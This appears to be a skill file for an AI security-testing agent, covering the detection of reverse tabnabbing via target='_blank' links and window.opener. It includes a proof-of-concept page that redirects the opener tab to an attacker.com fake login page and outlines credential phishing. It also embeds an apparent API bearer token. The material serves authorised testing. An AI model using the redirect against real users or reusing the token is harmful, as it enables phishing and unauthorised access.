---
name: tabnabbing
description: "Test for reverse tabnabbing vulnerabilities where target='_blank' links without rel='noopener noreferrer' allow the opened page to redirect the opener tab via window.opener, enabling phishing attacks against the target's users."
---

## When to use

- The target website contains outbound links with `target="_blank"`.
- User-generated content allows posting external links (forums, comments, profiles).
- Testing for phishing attack surface via trusted domain context.
- After identifying external links in the target's pages.

## Inputs

| Input | Detail |
|---|---|
| Target pages | Pages with external links opening in new tabs |
| User-generated content | Areas where users can post links |
| Link audit | List of `target="_blank"` links without `rel="noopener"` |
| Recording proxy | All requests through ARTEX recording proxy |

## Recording Proxy

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/page-with-links"
```

## HexBrain Intelligence

```bash
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/reports/search?query=tabnabbing+reverse+window.opener+noopener&limit=10"
```

HexBrain calls go DIRECTLY (no proxy).

## Procedure

### Phase 1 — Link Audit

1. **Find all `target="_blank"` links without `noopener`.**

   ```bash
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/" | \
     grep -oE '<a [^>]*target="_blank"[^>]*>' | \
     grep -v 'rel="[^"]*noopener' | \
     grep -v 'rel="[^"]*noreferrer'
   ```

2. **Check JavaScript-opened windows.**
   ```bash
   curl -sS "https://TARGET/assets/app.js" | \
     grep -oE "window\.open\([^)]*\)" | head -20
   # window.open() without 'noopener' in features string is vulnerable
   ```

3. **Check response headers for global protection.**
   ```bash
   curl -sI --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/" | grep -iE "(cross-origin-opener-policy|coop)"
   # COOP: same-origin prevents the attack globally
   ```

### Phase 2 — Vulnerability Confirmation

4. **Test if `window.opener` is accessible.** Create a test page on attacker-controlled domain:

   ```html
   <!-- Host this on attacker domain and click the vulnerable link -->
   <script>
   if (window.opener) {
     // Redirect the original tab to a phishing page
     window.opener.location = "https://attacker.com/fake-login";
     document.write("window.opener is accessible - VULNERABLE");
   } else {
     document.write("window.opener is null - SAFE");
   }
   </script>
   ```

5. **Test user-generated content links.** If the platform allows posting links:
   - Post a link to your controlled domain in a comment/profile/forum
   - Check if the rendered link has `target="_blank"` without `noopener`
   - If yes, clicking it allows your page to access `window.opener`

### Phase 3 — Impact Demonstration

6. **Demonstrate the phishing chain:**
   - User is on `https://TARGET/dashboard` (authenticated)
   - User clicks external link → opens `https://attacker.com` in new tab
   - Attacker page runs: `window.opener.location = "https://attacker.com/fake-target-login"`
   - Original tab silently navigates to phishing page
   - User switches back to original tab, sees "login page," enters credentials
   - Attacker captures credentials

7. **Check for COOP header as mitigation:**
   ```bash
   curl -sI --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/" | grep -i "cross-origin-opener-policy"
   # "same-origin" = protected
   # Missing = vulnerable (if target="_blank" without noopener exists)
   ```

## Severity Classification

| Finding | Severity | CVSS Estimate |
|---|---|---|
| Tabnabbing on login/authenticated pages + no COOP | Medium | 4.5 |
| Tabnabbing via user-generated content links | Medium | 4.0 |
| Tabnabbing on static pages only | Low | 2.5 |
| `target="_blank"` without `noopener` but COOP present | Informational | — |

## References

- OWASP — Reverse Tabnabbing
- CWE-1022: Use of Web Link to Untrusted Target with window.opener Access
- MDN — Link type noopener
- Cross-Origin-Opener-Policy (COOP) specification

## triage-validation hand-off

After completing tabnabbing testing, hand all findings to the [triage-validation](../triage-validation/SKILL.md) skill. Each finding must include:
- Candidate ID: `TAB-{sequential}`
- Source page and vulnerable link HTML
- Missing `rel="noopener noreferrer"` evidence
- Missing COOP header evidence
- Phishing impact assessment (authenticated context, login page proximity)
- Severity from the classification table above
